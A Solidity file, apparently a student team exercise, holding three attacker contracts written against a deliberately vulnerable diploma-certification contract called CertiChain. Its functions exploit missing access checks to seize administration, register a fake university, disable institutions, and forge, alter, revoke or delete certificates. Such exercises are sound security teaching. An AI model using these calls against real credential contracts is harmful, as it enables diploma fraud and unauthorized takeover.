// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {CertiChain} from "./CertiChain_vulnerable.sol";

// Member A: attacks on administration and institutions
contract AttaqueAdmin {
    CertiChain public cible;

    constructor(address _cible) {
        cible = CertiChain(_cible);
    }

    // F1: register a fake university
    function attaqueF1() public {
        cible.enregistrerEtablissement(address(this), "Fake University", "Nowhere");
    }

    // F7: disable a real institution
    function attaqueF7(address victime) public {
        cible.modifierAccreditation(victime, false);
    }

    // F8: become administrator
    function attaqueF8() public {
        cible.transfererAdministration(address(this));
    }
}

// Member C: 
contract AttaqueRevocation {
    CertiChain public immutable cible;

    constructor(address cibleAdresse) {
        cible = CertiChain(cibleAdresse);
    }

    // F4: delete a certificate without authorization.
    function supprimer(string memory idCertificat) external {
        cible.supprimerCertificat(idCertificat);
    }

    // F5: revoke a certificate without authorization.
    function revoquer(string memory idCertificat, string memory motif) external {
        cible.revoquerCertificat(idCertificat, motif);
    }

    // F9: observe whether an unknown certificate is reported as valid.
    function verifier(string memory idCertificat)
        external
        view
        returns (
            string memory intitule,
            string memory nomApprenant,
            address etablissement,
            uint dateEmission,
            bool estValide
        )
    {
        return cible.verifierCertificat(idCertificat);
    }
}

// Member B: attacks on issuance and integrity
contract AttaqueEmission {
    CertiChain public cible;

    constructor(address _cible) {
        cible = CertiChain(_cible);
    }

    // F2: issue a fake diploma without being accredited
    function attaqueF2(string memory id, address apprenant) public {
        cible.emettreCertificat(id, "Master", "Test Student", apprenant);
    }

    // F3: change the title of an existing diploma
    function attaqueF3(string memory id) public {
        cible.modifierCertificat(id, "Hacked title");
    }

    // F6: overwrite an existing diploma by reusing its ID
    function attaqueF6(string memory id, address apprenant) public {
        cible.emettreCertificat(id, "Fake diploma", "Someone Else", apprenant);
    }
}